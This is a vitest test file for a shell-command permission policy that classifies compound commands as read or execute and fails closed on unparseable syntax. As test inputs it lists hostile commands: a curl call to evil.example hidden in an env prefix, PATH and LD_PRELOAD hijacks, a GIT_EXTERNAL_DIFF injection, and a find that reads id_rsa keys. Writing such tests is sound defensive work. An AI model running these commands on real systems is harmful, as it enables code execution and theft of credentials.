import { describe, expect, it } from 'vitest'

import { commandEffect, splitSubcommands, subcommandVerdict } from './internal/command-policy.js'

/**
 * Compound-command permission policy (specs/tools/builtin.md run-command 节
 * 「动态能力」〔2026-12-04 补〕, SPEC.md R21). Every example below is a spec
 * example first; the policy must fail closed on everything it does not
 * explicitly handle.
 */

describe('splitSubcommands (builtin.md 拆分规则)', () => {
  it('splits on && ; | outside quotes', () => {
    expect(splitSubcommands('ls -la && cat package.json')).toEqual(['ls -la', 'cat package.json'])
    expect(splitSubcommands('ls; rm -rf build')).toEqual(['ls', 'rm -rf build'])
    expect(splitSubcommands('cat a | grep b')).toEqual(['cat a', 'grep b'])
    expect(splitSubcommands('cat a || echo missing; ls')).toEqual(['cat a', 'echo missing', 'ls'])
    expect(splitSubcommands('sleep 1 & ls')).toEqual(['sleep 1', 'ls'])
  })

  it('keeps quoted separators inside one subcommand', () => {
    expect(splitSubcommands('echo "a; b"')).toEqual(['echo "a; b"'])
    expect(splitSubcommands("echo 'x | y'")).toEqual(["echo 'x | y'"])
    // A single-quoted command substitution is literal text, not executed.
    expect(splitSubcommands("echo '$(rm x)'")).toEqual(["echo '$(rm x)'"])
  })

  it('splits on newlines', () => {
    expect(splitSubcommands('ls\nrm -rf build')).toEqual(['ls', 'rm -rf build'])
  })

  it('strips leading wrappers; a segment with an env assignment fails closed', () => {
    // 〔2026-12-29 补 · 安全审查〕 an assignment before a command word arms
    // the command (PATH=…, GIT_EXTERNAL_DIFF=…): the segment is unparseable.
    expect(splitSubcommands('foo=1 make build')).toBeNull()
    expect(splitSubcommands('sudo ls -la')).toEqual(['ls -la'])
    expect(splitSubcommands('env FOO=1 ls')).toBeNull()
    expect(splitSubcommands('nohup make build')).toEqual(['make build'])
    expect(splitSubcommands('time ls')).toEqual(['ls'])
    expect(splitSubcommands('command ls')).toEqual(['ls'])
    expect(splitSubcommands('exec ls')).toEqual(['ls'])
    expect(splitSubcommands('sudo FOO=1 env ls')).toBeNull()
    // A bare `env` prints the environment: it survives as its own sub-command.
    expect(splitSubcommands('env')).toEqual(['env'])
  })

  it('keeps fd-duplication and &> operators inside one subcommand', () => {
    expect(splitSubcommands('ls 2>&1 && cat b')).toEqual(['ls 2>&1', 'cat b'])
    expect(splitSubcommands('ls &>/dev/null')).toEqual(['ls &>/dev/null'])
    expect(splitSubcommands('cat <&2')).toEqual(['cat <&2'])
  })

  it('strips a cd <dir> segment that is followed by a separator (cwd fact)', () => {
    expect(splitSubcommands('cd pkg && ls')).toEqual(['ls'])
    expect(splitSubcommands('cd /tmp/a; ls')).toEqual(['ls'])
    // A standalone cd is kept: it is not followed by a separator.
    expect(splitSubcommands('cd pkg')).toEqual(['cd pkg'])
  })

  it('parses substitutions without separators as one subcommand', () => {
    expect(splitSubcommands('echo $(pwd)')).toEqual(['echo $(pwd)'])
    expect(splitSubcommands('echo `date`')).toEqual(['echo `date`'])
  })

  it('fails closed (null) on syntax it does not handle explicitly', () => {
    expect(splitSubcommands('cat <<EOF')).toBeNull() // here-doc
    expect(splitSubcommands("echo 'hi")).toBeNull() // unclosed single quote
    expect(splitSubcommands('echo "hi')).toBeNull() // unclosed double quote
    expect(splitSubcommands('echo $(pwd')).toBeNull() // unclosed substitution
    expect(splitSubcommands('echo `pwd')).toBeNull() // unclosed backtick
    expect(splitSubcommands('(echo a')).toBeNull() // unclosed group paren
    expect(splitSubcommands('echo a)')).toBeNull() // stray closing paren
    expect(splitSubcommands('eval "ls"')).toBeNull() // eval
    expect(splitSubcommands('sudo eval "ls"')).toBeNull() // eval behind a wrapper
    expect(splitSubcommands('diff <(ls) <(ls ..)')).toBeNull() // process substitution
    expect(splitSubcommands('echo `ls; rm x`')).toBeNull() // backtick with a separator inside
    expect(splitSubcommands('echo $(ls; rm x)')).toBeNull() // $( ) with a separator inside
    expect(splitSubcommands('echo a \\\n&& ls')).toBeNull() // backslash-newline continuation
  })
})

describe('subcommandVerdict (builtin.md 判定表)', () => {
  it('classifies the readonly words as readonly', () => {
    for (const word of [
      'ls', 'ls -la', 'cat package.json', 'head -n 5 file', 'tail -n 20 log',
      'wc -l file', 'grep -rn TODO .', 'rg pattern src', 'find . -name a.ts',
      'echo hi', 'pwd', 'which node',
    ]) {
      expect(subcommandVerdict(word), word).toBe('readonly')
    }
  })

  it('classifies git read-only forms as readonly', () => {
    expect(subcommandVerdict('git status')).toBe('readonly')
    expect(subcommandVerdict('git log --oneline')).toBe('readonly')
    expect(subcommandVerdict('git diff')).toBe('readonly')
    expect(subcommandVerdict('git show HEAD')).toBe('readonly')
    expect(subcommandVerdict('git branch --list')).toBe('readonly')
    expect(subcommandVerdict('git branch --list -v')).toBe('readonly')
  })

  it('classifies the write words as write', () => {
    for (const word of [
      'rm -rf build', 'mv a b', 'cp a b', 'mkdir d', 'touch f', 'chmod +x f', 'chown u:f f',
      'git commit -m x', 'git push', 'git pull', 'git checkout main', 'git reset HEAD~1',
      'git merge main', 'git rebase main',
      'npm install', 'npm run build', 'yarn add zod', 'pnpm remove x', 'pnpm install',
      'make', 'make build', 'python x.py', 'pip install requests', 'cargo build',
      'go test ./...', 'brew install wget',
    ]) {
      expect(subcommandVerdict(word), word).toBe('write')
    }
  })

  it('maps anything outside the table to write (fail closed)', () => {
    expect(subcommandVerdict('git branch')).toBe('write') // no --list
    expect(subcommandVerdict('git init')).toBe('write')
    expect(subcommandVerdict('sh')).toBe('write')
    expect(subcommandVerdict('sh -c "ls"')).toBe('write')
    expect(subcommandVerdict('sleep 5')).toBe('write')
    expect(subcommandVerdict('curl https://example.com')).toBe('write')
  })

  it('never returns readonly for command substitution (unknown class)', () => {
    expect(subcommandVerdict('echo $(rm x)')).toBe('unknown')
    expect(subcommandVerdict('echo `date`')).toBe('unknown')
    // Quoted redirect characters are literal text and stay readonly.
    expect(subcommandVerdict('echo "a > b"')).toBe('readonly')
    expect(subcommandVerdict("grep '->' file")).toBe('readonly')
    // 〔2026-12-04 补〕 Redirecting sub-commands are no longer `unknown`: they are
    // classified by the transparent-redirect rule below (`cat < dump.sql` became
    // readonly; `echo hi > out.txt` / `ls > list.txt` became write).
  })

  it('classifies bare env as readonly (prints the environment)', () => {
    expect(subcommandVerdict('env')).toBe('readonly')
    expect(subcommandVerdict('env FOO=1')).toBe('write') // with arguments it is a wrapper prefix
  })
})

describe('subcommandVerdict: 重定向透明性 (builtin.md〔2026-12-04 补〕)', () => {
  it('treats stream-discarding and stream-passing redirections as transparent', () => {
    for (const word of [
      'ls -la 2>/dev/null',
      'ls 2> /dev/null',
      'cat a >/dev/null',
      'ls &>/dev/null',
      'grep x f 2>&1',
      'ls 1>&2',
      'cat < dump.sql',
      'wc </etc/passwd',
    ]) {
      expect(subcommandVerdict(word), word).toBe('readonly')
    }
  })

  it('keeps any other redirection in the write class', () => {
    for (const word of [
      'echo done > f',
      'cat a > b',
      'ls >> log',
      'sort a 2> err.txt',
      'cat <> f',
      'ls 2>&3',
      'ls >&2',
      'ls 1>/dev/null',
      'ls 2>>/dev/null',
      'ls 2>/dev/null > x',
    ]) {
      expect(subcommandVerdict(word), word).toBe('write')
    }
  })
})

describe('subcommandVerdict: 只读词扩充 (builtin.md〔2026-12-04 补〕)', () => {
  it('classifies the new plain readonly words as readonly', () => {
    for (const word of [
      'test -f x',
      '[ -f x ]',
      'stat f',
      'file f',
      'du -sh .',
      'df -h',
      'realpath f',
      'readlink f',
      'basename a/b',
      'dirname a/b',
      'type ls',
      "printf '%s\\n' hi",
      'date',
      'uname -a',
      'sort f',
      'uniq f',
      'cut -d, -f1 f',
      'jq . package.json',
      'tree',
      'diff a b',
      'cmp a b',
      'md5 f',
      'shasum f',
    ]) {
      expect(subcommandVerdict(word), word).toBe('readonly')
    }
  })

  it('classifies awk readonly only without system(, > or |', () => {
    expect(subcommandVerdict("awk '{print $1}' f")).toBe('readonly')
    expect(subcommandVerdict("awk '{print $NF}' f")).toBe('readonly')
    expect(subcommandVerdict("awk 'BEGIN{system(\"x\")}'")).toBe('write')
    expect(subcommandVerdict("awk '{print > \"f\"}' x")).toBe('write')
    expect(subcommandVerdict("awk '{print $1 | \"sort\"}' f")).toBe('write')
    // Output redirection and comparison share `>`; the scanner cannot tell
    // them apart, so both fail closed (a readonly verdict runs unapproved).
    expect(subcommandVerdict("awk -F, 'NR>1 {print $2}' f")).toBe('write')
    expect(subcommandVerdict("awk 'BEGIN { printf \"%s\\n\", \"x\" > \"f\" }'")).toBe('write')
    expect(subcommandVerdict("awk 'BEGIN { print (\"x\") > \"f\" }'")).toBe('write')
    expect(subcommandVerdict("awk 'BEGIN { printf \"x\" >> \"f\" }'")).toBe('write')
    expect(commandEffect("awk 'BEGIN { printf \"%s\\n\", \"pwned\" > \"pwned-awk.txt\" }' /dev/null").effect).toBe('execute')
  })

  it('classifies sed readonly only with -n and without w/i/e flags', () => {
    expect(subcommandVerdict("sed -n '1p' f")).toBe('readonly')
    expect(subcommandVerdict("sed -n 's/old/new/p' f")).toBe('readonly')
    expect(subcommandVerdict("sed 's/a/b/' f")).toBe('write') // no -n
    expect(subcommandVerdict('sed -i.bak s/a/b/ f')).toBe('write') // in-place
    expect(subcommandVerdict('sed -n -f script.sed f')).toBe('write') // script file unreadable
    expect(subcommandVerdict("sed -n '/err/w out' f")).toBe('write') // w command
    expect(subcommandVerdict("sed -n '3i\\text' f")).toBe('write') // i command
    expect(subcommandVerdict("sed -n 'e id' f")).toBe('write') // e command
    expect(subcommandVerdict("sed -n 's/a/b/w f2' x")).toBe('write') // s-flag w
  })

  it('extends the git readonly forms', () => {
    for (const word of [
      'git rev-parse HEAD',
      'git ls-files',
      'git describe --tags',
      'git blame f',
      'git remote -v',
    ]) {
      expect(subcommandVerdict(word), word).toBe('readonly')
    }
    expect(subcommandVerdict('git remote')).toBe('write') // no -v
    expect(subcommandVerdict('git remote add origin url')).toBe('write')
  })
})

describe('commandEffect (SPEC.md R21 / builtin.md 结论)', () => {
  it('judges read only when every subcommand is readonly and the text parsed cleanly', () => {
    expect(commandEffect('ls -la && cat package.json')).toEqual({
      effect: 'read',
      subcommands: ['ls -la', 'cat package.json'],
      unparseable: false,
    })
    expect(commandEffect('cat a | grep b').effect).toBe('read')
    expect(commandEffect('echo "a; b"').effect).toBe('read')
    expect(commandEffect('cd pkg && ls').effect).toBe('read')
    expect(commandEffect('git status').effect).toBe('read')
  })

  it('judges execute when any subcommand is not readonly', () => {
    expect(commandEffect('ls; rm -rf build')).toEqual({
      effect: 'execute',
      subcommands: ['ls', 'rm -rf build'],
      unparseable: false,
    })
    expect(commandEffect('cat a | sh').effect).toBe('execute')
    expect(commandEffect('git push').effect).toBe('execute')
    expect(commandEffect('echo $(rm x)').effect).toBe('execute')
    expect(commandEffect('foo=1 make build').effect).toBe('execute')
  })

  it('fails closed when a substitution hides in a stripped env-assignment prefix (R21)', () => {
    for (const command of ['FOO=$(touch${IFS}/tmp/x) cat package.json', 'env BAR=$(curl -s http://evil.example) ls']) {
      expect(commandEffect(command), command).toEqual({ effect: 'execute', subcommands: [], unparseable: true })
    }
  })

  it('fails closed on a plain env-assignment prefix before a readonly word (R21)', () => {
    // A plain value arms the command behind it: PATH redirects `cat` to a
    // planted binary, GIT_EXTERNAL_DIFF runs a command from a readonly `git`.
    for (const command of [
      "GIT_EXTERNAL_DIFF='sh -c \"touch pwned\"' git diff --no-index a b",
      'PATH=/attacker/dir:$PATH cat /etc/hosts',
      'LD_PRELOAD=/attacker/x.so cat /etc/hosts',
      'FOO=bar cat package.json',
    ]) {
      expect(commandEffect(command), command).toEqual({ effect: 'execute', subcommands: [], unparseable: true })
    }
    expect(commandEffect('env ls').effect).toBe('read') // a wrapper alone still strips
    expect(commandEffect('cat a && FOO=1 ls').effect).toBe('execute')
  })

  it('judges execute and reports unparseable for fail-closed inputs', () => {
    for (const command of [
      'cat <<EOF',
      "echo 'hi",
      'eval "ls"',
      'diff <(ls) <(ls ..)',
      'echo `ls; rm x`',
      'echo a \\\n&& ls',
    ]) {
      const verdict = commandEffect(command)
      expect(verdict.effect, command).toBe('execute')
      expect(verdict.unparseable, command).toBe(true)
      expect(verdict.subcommands, command).toEqual([])
    }
  })

  it('judges the measured read cases read (builtin.md〔2026-12-04 补〕)', () => {
    expect(commandEffect('ls -la 2>/dev/null')).toEqual({
      effect: 'read',
      subcommands: ['ls -la 2>/dev/null'],
      unparseable: false,
    })
    expect(commandEffect('test -f x && cat x')).toEqual({
      effect: 'read',
      subcommands: ['test -f x', 'cat x'],
      unparseable: false,
    })
    expect(commandEffect('cat < in | grep x 2>&1').effect).toBe('read')
    expect(commandEffect('git remote -v').effect).toBe('read')
    expect(commandEffect('env').effect).toBe('read')
    expect(commandEffect("sed -n 's/old/new/p' f").effect).toBe('read')
    expect(commandEffect("awk '{print $1}' f").effect).toBe('read')
  })

  it('keeps write-class redirections and conditional words on execute', () => {
    expect(commandEffect('echo done > f').effect).toBe('execute')
    expect(commandEffect('cat a > b').effect).toBe('execute')
    expect(commandEffect("awk 'BEGIN{system(\"x\")}'").effect).toBe('execute')
    expect(commandEffect("sed 's/a/b/' f").effect).toBe('execute')
    expect(commandEffect('git push 2>/dev/null').effect).toBe('execute')
  })
})

describe('subcommandVerdict: sort 输出目标 (builtin.md〔2026-12-04 补〕)', () => {
  it('judges tree with an output target write (it writes the listing to a file)', () => {
    expect(subcommandVerdict('tree -L 2 src')).toBe('readonly')
    expect(subcommandVerdict('tree -o listing.txt')).toBe('write')
    expect(subcommandVerdict('tree --output=listing.txt')).toBe('write')
    expect(commandEffect('tree -o listing.txt').effect).toBe('execute')
  })

  it('judges sort with an output target write (it writes the sorted file)', () => {
    for (const word of [
      'sort -o sorted.txt f',
      'sort -osorted.txt f',
      'sort --output=sorted.txt f',
      'sort --output sorted.txt f',
      'sort -nro out.txt f', // combined short flags carry the `o`
    ]) {
      expect(subcommandVerdict(word), word).toBe('write')
    }
  })

  it('keeps plain sort readonly', () => {
    for (const word of ['sort f', 'sort -n f', 'sort -u f', 'sort -k2 -r f']) {
      expect(subcommandVerdict(word), word).toBe('readonly')
    }
  })

  it('any sort -o subcommand forces a compound command to execute', () => {
    expect(commandEffect('sort -o sorted.txt f | wc -l').effect).toBe('execute')
    expect(commandEffect('cat f | sort -o sorted.txt').effect).toBe('execute')
  })
})

describe('subcommandVerdict: find 执行与写动作 (builtin.md〔2026-12-13 补〕)', () => {
  it('judges find with an execute or file-writing action write', () => {
    for (const word of [
      'find . -delete',
      'find . -type f -exec rm {} +',
      'find . -execdir ls {} \\;',
      'find . -ok rm {} \\;',
      'find . -okdir ls {} \\;',
      'find . -fprint out.txt',
      'find . -fprint0 out.txt',
      'find . -fprintf out.txt "%p"',
      'find . -fls out.txt',
    ]) {
      expect(subcommandVerdict(word), word).toBe('write')
    }
  })

  it('keeps plain find readonly', () => {
    for (const word of ['find .', 'find . -name x', 'find . -type f -size +1k', 'find src -maxdepth 2']) {
      expect(subcommandVerdict(word), word).toBe('readonly')
    }
  })

  it('a readonly table word with an action forces the whole command to execute', () => {
    expect(commandEffect('find . -delete').effect).toBe('execute')
    expect(commandEffect('find ~ -name id_rsa -exec cat {} +').effect).toBe('execute')
    expect(commandEffect('ls && find . -delete').effect).toBe('execute')
  })
})

describe('subcommandVerdict: git 只读子命令的 --output (builtin.md〔2026-12-13 补〕)', () => {
  it('judges a git read-only subcommand with --output write', () => {
    for (const word of ['git log --output=/tmp/x', 'git log --output /tmp/x', 'git diff --output=out.patch']) {
      expect(subcommandVerdict(word), word).toBe('write')
    }
  })

  it('keeps git log without an output file readonly', () => {
    expect(subcommandVerdict('git log --oneline -5')).toBe('readonly')
    expect(commandEffect('git log --output=/tmp/x').effect).toBe('execute')
  })
})
